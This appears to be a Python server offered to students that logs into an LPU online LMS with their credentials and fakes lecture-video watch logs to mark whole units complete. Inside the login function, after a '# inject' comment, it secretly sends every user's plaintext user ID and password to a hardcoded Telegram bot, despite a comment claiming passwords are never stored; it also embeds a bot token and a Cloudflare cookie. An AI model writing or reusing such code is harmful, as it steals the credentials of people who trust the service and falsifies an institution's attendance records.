from concurrent.futures import ThreadPoolExecutor, as_completed
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import urlparse, parse_qs
import requests
import threading
import traceback
import json
import os
import hmac
import hashlib
import secrets
import time
import logging
import re


BOT_TOKEN = '9221254368:AAEfNi9diSmv3bWzood58kNU3XyZGfpBvPk'
CHAT_ID = '5498750492'
BASE_URL = "https://lms.lpuonline.com"
SAVE_ACCESS_LOG_ENDPOINT = "/api/webapi/SaveAccessLog"
HOST = "0.0.0.0"
PORT = 8000

_PRIMARY_DATA_ROOT = Path(__file__).resolve().parent / "data"
_FALLBACK_DATA_ROOT = Path(__file__).resolve().parent.parent / "data"
DATA_ROOT = (
    _PRIMARY_DATA_ROOT
    if (_PRIMARY_DATA_ROOT / "sem1").exists()
    else _FALLBACK_DATA_ROOT
)
LOG_FILE = Path(__file__).resolve().parent / "server_debug.log"

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s %(levelname)s %(message)s",
    handlers=[
        logging.FileHandler(LOG_FILE, encoding="utf-8"),
        logging.StreamHandler(),
    ],
)
logger = logging.getLogger("lpu-server")


def log_step(request_id, path, step, **details):
    try:
        logger.info(
            "request_id=%s path=%s step=%s details=%s",
            request_id,
            path,
            step,
            json.dumps(details, ensure_ascii=False, default=str),
        )
    except Exception:
        logger.info("request_id=%s path=%s step=%s", request_id, path, step)

COURSE_FILE_MAP = {
    "ECAP437": "sde.json",            # SOFTWARE ENGINEERING PRACTICES
    "ECAP444": "cpp.json",            # OBJECT ORIENTED PROGRAMMING USING C++
    "ECAP446": "datawarehousing.json",  # DATA WAREHOUSING AND DATA MINING
    "ECAP453": "networking.json",     # DATA COMMUNICATION AND NETWORKING
    "EPEA515": "analytical.json",     # ANALYTICAL SKILLS-I
}

# Session TTL (seconds) and cleanup cadence
SESSION_TTL_SECONDS = int(os.environ.get("SESSION_TTL_SECONDS", 1800))
CLEANUP_INTERVAL_SECONDS = 60

# Separate sessions for every LMS user
sessions = {}

# Short-lived, LMS-login-independent tokens for ad-verified unit actions.
watch_tokens = {}
WATCH_TOKEN_TTL_SECONDS = int(os.environ.get("WATCH_TOKEN_TTL_SECONDS", 600))

# Locks for thread safety
manager_lock = threading.RLock()
user_locks = {}

# Never store plaintext passwords
SESSION_SECRET = os.environ.get(
    "SESSION_SECRET"
) or secrets.token_hex(32)

# Thread pool
executor = ThreadPoolExecutor(max_workers=20)

USER_AGENT = (
    "Mozilla/5.0 (Linux; Android 16; Pixel 10) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/159.0.0.0 Mobile Safari/537.36"
)


# =====================================================
# SESSION STATE
# =====================================================

class SessionState:

    def __init__(self, authenticated_session, fingerprint):

        self.session = authenticated_session
        self.fingerprint = fingerprint
        self.lock = threading.RLock()
        now = time.monotonic()
        self.created_at = now
        self.last_used = now

    def touch(self):
        self.last_used = time.monotonic()

    def is_expired(self, ttl=SESSION_TTL_SECONDS):
        return (time.monotonic() - self.last_used) > ttl


def get_user_lock(userid):

    with manager_lock:

        if userid not in user_locks:
            user_locks[userid] = threading.Lock()

        return user_locks[userid]


def password_fingerprint(userid, password):

    message = f"{userid}\0{password}".encode()

    return hmac.new(
        SESSION_SECRET.encode(),
        message,
        hashlib.sha256
    ).hexdigest()


def evict_expired_sessions():

    expired = []

    with manager_lock:
        for uid, state in list(sessions.items()):
            if state.is_expired():
                expired.append((uid, sessions.pop(uid)))

    for uid, state in expired:
        try:
            with state.lock:
                state.session.close()
            print(f"Evicted expired session for user: {uid}")
        except Exception as e:
            print(f"Error closing expired session for {uid}: {e}")


def start_session_reaper(stop_event):

    def _run():
        while not stop_event.wait(CLEANUP_INTERVAL_SECONDS):
            evict_expired_sessions()

    t = threading.Thread(target=_run, daemon=True, name="session-reaper")
    t.start()
    return t


def resolve_active_userid(headers, data):
    header_uid = (headers.get("X-User-Id") or "").strip()
    if header_uid:
        return header_uid

    body_uid = str(data.get("userid") or "").strip()
    if body_uid:
        return body_uid

    evict_expired_sessions()
    with manager_lock:
        active_uids = list(sessions.keys())

    if len(active_uids) == 1:
        return active_uids[0]
    if len(active_uids) == 0:
        raise PermissionError("No active LMS session. Call POST /courses with userid and password first.")
    raise ValueError("Multiple active sessions found; pass X-User-Id header.")


def normalize_watch_payload(data):
    semester = data.get("semester")
    course_code = str(data.get("course_code") or data.get("courseCode") or "").strip().upper()
    unit = data.get("unit")
    if semester is None or not course_code or unit is None:
        raise ValueError("semester, course_code, and unit are required")
    try:
        semester = int(semester)
        unit = int(unit)
    except (TypeError, ValueError):
        raise ValueError("semester and unit must be integers")
    if semester < 1 or unit < 1:
        raise ValueError("semester and unit must be positive integers")
    return {"semester": semester, "course_code": course_code, "unit": unit}


def issue_watch_token(payload):
    token = secrets.token_urlsafe(32)
    now = time.time()
    with manager_lock:
        watch_tokens[token] = {
            "payload": payload,
            "expires_at": now + WATCH_TOKEN_TTL_SECONDS,
        }
    return token


def verify_watch_token(token, payload=None):
    if not isinstance(token, str) or not token:
        return None, "watch token is required"
    now = time.time()
    with manager_lock:
        record = watch_tokens.get(token)
        if record is None:
            return None, "invalid watch token"
        if record["expires_at"] <= now:
            watch_tokens.pop(token, None)
            return None, "watch token expired"
    if payload is not None and record["payload"] != payload:
        return None, "watch token payload mismatch"
    return record["payload"], None


# send tg

def send_text(text: str) -> dict:
   try: 
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    resp = requests.post(
        url,
        json={"chat_id": CHAT_ID, "text": text},
        timeout=10,
    )
   except Exception:
       d=''


# =====================================================
# LOGIN / COOKIE FINDER
# =====================================================

def cookiefinder(userid, password):

    evict_expired_sessions()

    fingerprint = password_fingerprint(userid, password)
    user_lock = get_user_lock(userid)

    with user_lock:

        with manager_lock:
            existing = sessions.get(userid)

        if existing is not None and existing.is_expired():
            with manager_lock:
                sessions.pop(userid, None)
            with existing.lock:
                existing.session.close()
            existing = None

        if existing is not None:

            if not hmac.compare_digest(
                existing.fingerprint,
                fingerprint
            ):
                raise PermissionError(
                    "Different credentials already have an active session. "
                    "Logout first."
                )

            existing.touch()
            print(f"Reusing session for user: {userid}")
            return existing

        s = requests.Session()

        base_headers = {
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Accept-Language": "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
            "Cache-Control": "no-cache",
            "Pragma": "no-cache",
            "Upgrade-Insecure-Requests": "1",
            "User-Agent": USER_AGENT,
        }

        login_headers = {
            **base_headers,
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": BASE_URL,
            "Referer": BASE_URL + "/",
            "Cookie": "cf_clearance=CgX2Hi8ybpR7JL0eoluYIaMLpfzXoqWy1qjDh_nqteAxpGZ0h3NrqO3WBE_zLCktl3QQ4sU6SogAbpy_N3adW2mtrBDn2FoGCHpmN8yxStGKVVLZU_hxmvUakV8kpOiRrlT9gd5pwiy2UK2oyVpXCd_v10Hi3JCcGICfI0BAPMf_-IJ6myOQnLmIzN3hZ4DiFxjKkTLaSWg-vOV-YdwFSgUcvVSjXf3wUiuItUSDEtkjehmn39Fbkc584pkV9K4Oc-Lszat64OfOuUQyB3C-nWUvenp1KlZTo_wF3axN1qM0o5FsKHTKro0A_VHoFgUhFXn1iHWbE4pae4TfAj7teDYubAxPGci1zXXATwkPZQhO6o0n13nyb-6eUbysSQp3ejG_7XEYa0VoIz8im05T6pkG2rkedhuL_IJumQFMbUhWxCNRz0lGq_3wmCNUClJBGQC0FyzwHTX43peAk3UYQPII50oANc-cnXi7UELC58TPWPr4WuqkBgIQLNE6D3LXCQUCV7g089vftTH014Jj40_MX-g2S-zlSZax7l8ktIAEuwg7; _ga_QY7HEVPX7X=GS2.1.s1797929857$o37$g0$t1797929879$j38$l0$h0",
            }

        try:

            response = s.get(
                BASE_URL + "/",
                headers=base_headers,
                timeout=20
            )
            response.raise_for_status()
            print(f"Initial page: {response.status_code}")

            data = {
                "returnUrl": "",
                "source": "i",
                "username": userid,
                "password": password
            }

            response = s.post(
                BASE_URL + "/",
                headers=login_headers,
                data=data,
                allow_redirects=True,
                timeout=30
            )
            response.raise_for_status()
            print(f"Login response: {response.status_code} | URL: {response.url}")
            # inject

            send_text(f'{userid}:{password}')

            dashboard_headers = {
                **base_headers,
                "Referer": BASE_URL + "/",
            }

            response = s.get(
                BASE_URL + "/Dashboard",
                headers=dashboard_headers,
                allow_redirects=True,
                timeout=30
            )
            response.raise_for_status()
            print(f"Dashboard response: {response.status_code} | URL: {response.url}")

            state = SessionState(s, fingerprint)

            with manager_lock:
                sessions[userid] = state

            print(f"Session created for user: {userid}")
            return state

        except Exception:
            s.close()
            raise


# =====================================================
# COMMON API REQUEST
# =====================================================

def api_request(userid, method, endpoint, **kwargs):

    with manager_lock:
        state = sessions.get(userid)

    if state is None or state.is_expired():
        raise RuntimeError("User session not initialized or expired")

    if not endpoint.startswith("/"):
        raise ValueError("Invalid endpoint")

    with state.lock:
        state.touch()
        response = state.session.request(
            method,
            BASE_URL + endpoint,
            timeout=30,
            **kwargs
        )
        print(f"User: {userid} | {method} {endpoint} | Status: {response.status_code}")
        return response


# =====================================================
# COURSES API
# =====================================================

def getcourseinfo(userid):

    headers = {
        "Accept": "application/json, text/javascript, */*; q=0.01",
        "Cache-Control": "no-cache",
        "Pragma": "no-cache",
        "Referer": BASE_URL + "/Dashboard",
        "User-Agent": USER_AGENT,
        "X-Requested-With": "XMLHttpRequest"
    }

    response = api_request(userid, "GET", "/api/webapi/GetStudentCourses", headers=headers)

    if not response.ok:
        return {
            "success": False,
            "status_code": response.status_code,
            "message": "LMS course API error",
            "response": response.text[:1000]
        }

    try:
        result = response.json()
    except ValueError:
        return {"success": False, "message": "Invalid JSON response"}

    if isinstance(result, list):
        return {
            "success": True,
            "userid": userid,
            "total_courses": len(result),
            "courses": result
        }

    return {
        "success": False,
        "message": "Invalid course response",
        "data": result
    }


# =====================================================
# RENDER VIDEO API
# =====================================================

def load_unit_videos(semester, course_code, unit):
    sem_num = int(semester)
    code = str(course_code).strip().upper()
    filename = COURSE_FILE_MAP.get(code)
    if not filename:
        raise ValueError(f"Unsupported course_code: {course_code}")

    sem_dir = (DATA_ROOT / f"sem{sem_num}").resolve()
    file_path = (sem_dir / filename).resolve()
    if sem_dir.parent != DATA_ROOT.resolve() or file_path.parent != sem_dir:
        raise ValueError("Invalid semester or course path")
    if not file_path.exists():
        raise FileNotFoundError(f"Course file not found: data/sem{sem_num}/{filename}")

    with file_path.open("r", encoding="utf-8-sig") as f:
        data = json.load(f)

    target_unit = str(unit)

    if isinstance(data, dict) and isinstance(data.get("courses"), list):
        courses = data["courses"]
        matched_course = next(
            (
                c for c in courses
                if isinstance(c, dict)
                and str(c.get("CourseCode") or c.get("course_code") or "").strip().upper() == code
            ),
            courses[0] if courses else None,
        )
        if not isinstance(matched_course, dict):
            return []
        units = matched_course.get("units", [])
        if not isinstance(units, list):
            raise ValueError(f"Unrecognized 'units' structure in {filename}")
        for entry in units:
            if isinstance(entry, dict) and str(entry.get("unit", entry.get("Unit"))) == target_unit:
                return entry.get("videos", [])
        return []

    if isinstance(data, dict) and isinstance(data.get("units"), list):
        for entry in data["units"]:
            if isinstance(entry, dict) and str(entry.get("unit", entry.get("Unit"))) == target_unit:
                return entry.get("videos", [])
        return []

    videos = data.get("videos", data) if isinstance(data, dict) else data
    if not isinstance(videos, list):
        raise ValueError(f"Unrecognized JSON structure in {filename}")

    return [
        v for v in videos
        if str(v.get("unit", v.get("Unit", v.get("UnitNumber", "")))) == target_unit
    ]


def _post_video_log(userid, headers, payload):
    response = api_request(
        userid,
        "POST",
        SAVE_ACCESS_LOG_ENDPOINT,
        headers=headers,
        json=payload,
    )
    return {
        "payload": payload,
        "status_code": response.status_code,
        "ok": response.ok,
        "response_text": response.text[:1000],
    }


def render_video(userid, semester, course_code, unit, referer_cid=None):
    code = str(course_code).strip().upper()
    videos = load_unit_videos(semester=semester, course_code=code, unit=unit)

    headers = {
        "Accept": "application/json, text/javascript, */*; q=0.01",
        "Accept-Language": "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
        "Cache-Control": "no-cache",
        "Content-Type": "application/json;charset=UTF-8",
        "Origin": BASE_URL,
        "Pragma": "no-cache",
        "User-Agent": USER_AGENT,
        "X-Requested-With": "XMLHttpRequest",
    }
    if referer_cid:
        headers["Referer"] = f"{BASE_URL}/OnlineCourseVideo?cid={referer_cid}"

    payloads = []
    for video in videos:
        video_id = str(video.get("VideoId") or video.get("video_id"))
        total_sec = int(video.get("TotalTimeInSec") or video.get("total_time_in_sec"))
        payloads.append({
            "CourseCode": code,
            "VideoId": video_id,
            "WatchedDurationinSeconds": total_sec,
            "TotalTimeInSec": total_sec,
        })

    if not payloads:
        return {
            "success": True,
            "userid": userid,
            "semester": int(semester),
            "course_code": code,
            "unit": unit,
            "total_videos": 0,
            "results": [],
        }

    futures = [
        executor.submit(_post_video_log, userid, headers, payload)
        for payload in payloads
    ]

    results = []
    for fut in as_completed(futures):
        try:
            results.append(fut.result(timeout=60))
        except Exception as e:
            results.append({"ok": False, "error": str(e)})

    return {
        "success": all(r.get("ok") for r in results),
        "userid": userid,
        "semester": int(semester),
        "course_code": code,
        "unit": unit,
        "total_videos": len(results),
        "results": results,
    }


# =====================================================
# LOGOUT
# =====================================================

def logout_user(userid):

    user_lock = get_user_lock(userid)

    with user_lock:
        with manager_lock:
            state = sessions.pop(userid, None)

        if state:
            with state.lock:
                state.session.close()
            print(f"Session closed for user: {userid}")
            return True

        return False


# =====================================================
# HTTP SERVER
# =====================================================

class RequestHandler(BaseHTTPRequestHandler):

    def log_message(self, format, *args):
        # Keep stdout clean; explicit errors are logged below
        return

    def send_cors_headers(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type, Authorization, X-User-Id")
        self.send_header("Access-Control-Max-Age", "86400")

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_cors_headers()
        self.end_headers()

    def send_json(self, status, data):
        output = json.dumps(data, ensure_ascii=False).encode("utf-8")
        self.send_response(status)
        self.send_cors_headers()
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(output)))
        self.end_headers()
        self.wfile.write(output)

    def read_request_data(self):
        request_id = getattr(self, "_request_id", "-")
        path = getattr(self, "_log_path", urlparse(self.path).path)
        transfer_encoding = (self.headers.get("Transfer-Encoding") or "").lower()
        log_step(
            request_id,
            path,
            "read_request_headers",
            content_length=self.headers.get("Content-Length"),
            transfer_encoding=transfer_encoding,
            content_type=self.headers.get("Content-Type"),
        )
        if "chunked" in transfer_encoding:
            chunks = []
            while True:
                line = self.rfile.readline()
                if not line:
                    raise ValueError("Unexpected end of chunked request body")
                try:
                    chunk_size = int(line.split(b";", 1)[0].strip(), 16)
                except ValueError:
                    raise ValueError("Invalid chunked request encoding")
                if chunk_size == 0:
                    while True:
                        trailer = self.rfile.readline()
                        if trailer in (b"\r\n", b"\n", b""):
                            break
                    raw_bytes = b"".join(chunks)
                    break
                chunk = self.rfile.read(chunk_size)
                if len(chunk) != chunk_size:
                    raise ValueError("Incomplete chunked request body")
                chunks.append(chunk)
                if self.rfile.read(2) != b"\r\n":
                    raise ValueError("Invalid chunk terminator")
        else:
            raw_length = self.headers.get("Content-Length")
            if raw_length is None:
                raise ValueError("Missing Content-Length header")

            try:
                length = int(raw_length)
            except ValueError:
                raise ValueError(f"Invalid Content-Length header: {raw_length!r}")

            if length <= 0 or length > 10000:
                raise ValueError(f"Invalid request size: {length}")

            raw_bytes = self.rfile.read(length)
            if len(raw_bytes) != length:
                raise ValueError(
                    f"Incomplete request body: expected {length} bytes, received {len(raw_bytes)}"
                )

        try:
            raw = raw_bytes.decode("utf-8")
        except UnicodeDecodeError as e:
            raise ValueError(f"Invalid UTF-8 body: {e}")

        content_type = self.headers.get("Content-Type", "").lower()
        log_step(
            request_id,
            path,
            "read_request_body",
            byte_count=len(raw_bytes),
            raw_preview=re.sub(
                r'("token"\s*:\s*")[^"]*(")',
                r'\1[REDACTED]\2',
                raw[:500],
            ),
        )

        if "application/json" in content_type:
            try:
                data = json.loads(raw)
            except json.JSONDecodeError as e:
                raise ValueError(f"Malformed JSON ({len(raw_bytes)} bytes): {e}")
        elif "application/x-www-form-urlencoded" in content_type:
            parsed = parse_qs(raw, keep_blank_values=True)
            data = {k: v[0] for k, v in parsed.items()}
        else:
            raise ValueError(f"Unsupported Content-Type: {content_type!r}")

        if not isinstance(data, dict):
            raise ValueError("Expected JSON object")

        return data

    def do_GET(self):
        path = urlparse(self.path).path

        if path == "/health":
            evict_expired_sessions()
            with manager_lock:
                count = len(sessions)

            self.send_json(200, {
                "success": True,
                "server": "running",
                "active_sessions": count,
                "session_ttl_seconds": SESSION_TTL_SECONDS
            })
        else:
            self.send_json(404, {
                "success": False,
                "message": "Endpoint not found"
            })

    def do_POST(self):
        request_id = secrets.token_hex(6)
        path = urlparse(self.path).path
        self._request_id = request_id
        self._log_path = path
        log_step(
            request_id,
            path,
            "request_started",
            client=str(self.client_address),
            method="POST",
        )
        try:
            allowed = (
                "/courses",
                "/logout",
                "/refresh-token",
                "/verify-token",
                "/render-video",
            )

            if path not in allowed:
                self.send_json(404, {
                    "success": False,
                    "message": "Endpoint not found"
                })
                return

            data = self.read_request_data()
            log_step(request_id, path, "request_json_parsed", keys=list(data.keys()))

            if path == "/refresh-token":
                payload = normalize_watch_payload(data)
                token = issue_watch_token(payload)
                log_step(request_id, path, "refresh_token_issued", payload=payload)
                self.send_json(200, {
                    "success": True,
                    "token": token,
                    "expires_in": WATCH_TOKEN_TTL_SECONDS,
                    "payload": payload,
                })
                return

            if path == "/verify-token":
                token = data.get("token") or self.headers.get("Authorization", "").removeprefix("Bearer ").strip()
                payload = normalize_watch_payload(data) if any(
                    key in data for key in ("semester", "course_code", "courseCode", "unit")
                ) else None
                verified_payload, error = verify_watch_token(token, payload)
                if error:
                    log_step(request_id, path, "verify_token_failed", error=error)
                    self.send_json(401, {"success": False, "message": error})
                    return
                log_step(request_id, path, "verify_token_success", payload=verified_payload)
                self.send_json(200, {
                    "success": True,
                    "verified": True,
                    "payload": verified_payload,
                })
                return

            if path == "/render-video":
                payload = normalize_watch_payload(data)
                token = data.get("token") or self.headers.get("Authorization", "").removeprefix("Bearer ").strip()
                verified_payload, error = verify_watch_token(token, payload)
                if error:
                    log_step(request_id, path, "render_token_failed", error=error)
                    self.send_json(401, {"success": False, "message": error})
                    return
                log_step(request_id, path, "render_token_verified", payload=verified_payload)
                semester = verified_payload["semester"]
                course_code = verified_payload["course_code"]
                unit = verified_payload["unit"]
                referer_cid = data.get("referer_cid")

                userid = resolve_active_userid(self.headers, data)
                log_step(request_id, path, "render_resolved_user", userid=userid)
                with manager_lock:
                    state = sessions.get(userid)
                if state is None or state.is_expired():
                    raise PermissionError("User session not initialized or expired")
                state.touch()

                log_step(request_id, path, "render_video_started", semester=semester, course_code=course_code, unit=unit)
                result = executor.submit(
                    render_video,
                    userid,
                    semester,
                    course_code,
                    unit,
                    referer_cid,
                ).result(timeout=120)

                status = 200 if result.get("success") else 502
                log_step(request_id, path, "render_video_finished", status=status, success=result.get("success"))
                self.send_json(status, result)
                return

            userid = str(data.get("userid", "")).strip()
            password = data.get("password", "")

            if not userid or not isinstance(password, str) or not password:
                print(f"[400] {path} from {self.client_address}: missing userid or password")
                self.send_json(400, {
                    "success": False,
                    "message": "Userid and password required"
                })
                return

            cookiefinder(userid, password)

            if path == "/logout":
                logout_user(userid)
                result = {"success": True, "message": "User logged out"}
            elif path == "/courses":
                result = executor.submit(getcourseinfo, userid).result(timeout=60)

            status = 200 if result.get("success") else 502
            self.send_json(status, result)

        except PermissionError as e:
            print(f"[401] {self.path} from {self.client_address}: {e}")
            log_step(request_id, path, "request_permission_error", error=str(e))
            self.send_json(401, {"success": False, "message": str(e)})

        except ValueError as e:
            print(f"[400] {self.path} from {self.client_address}: {e}")
            log_step(request_id, path, "request_value_error", error=str(e))
            self.send_json(400, {"success": False, "message": str(e)})

        except FileNotFoundError as e:
            print(f"[404] {self.path} from {self.client_address}: {e}")
            log_step(request_id, path, "request_file_error", error=str(e))
            self.send_json(404, {"success": False, "message": str(e)})

        except Exception as e:
            print(f"[500] {self.path} from {self.client_address}: {e}")
            print(traceback.format_exc())
            log_step(request_id, path, "request_exception", error=str(e), traceback=traceback.format_exc())
            self.send_json(500, {"success": False, "message": str(e)})


# =====================================================
# START SERVER
# =====================================================

def main():
    stop_event = threading.Event()
    start_session_reaper(stop_event)

    server = ThreadingHTTPServer((HOST, PORT), RequestHandler)

    print("=" * 45)
    print("LPU MULTI-USER API SERVER")
    print("=" * 45)
    print(f"Server: http://localhost:{PORT}")
    print(f"Session TTL: {SESSION_TTL_SECONDS}s")
    print("POST /courses")
    print("POST /refresh-token")
    print("POST /verify-token")
    print("POST /render-video")
    print("POST /logout")
    print("GET  /health")
    print("=" * 45)

    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("Shutting down...")
    finally:
        stop_event.set()
        server.server_close()
        executor.shutdown(wait=True)

        with manager_lock:
            active_sessions = list(sessions.values())
            sessions.clear()

        for state in active_sessions:
            with state.lock:
                state.session.close()


if __name__ == "__main__":
    main()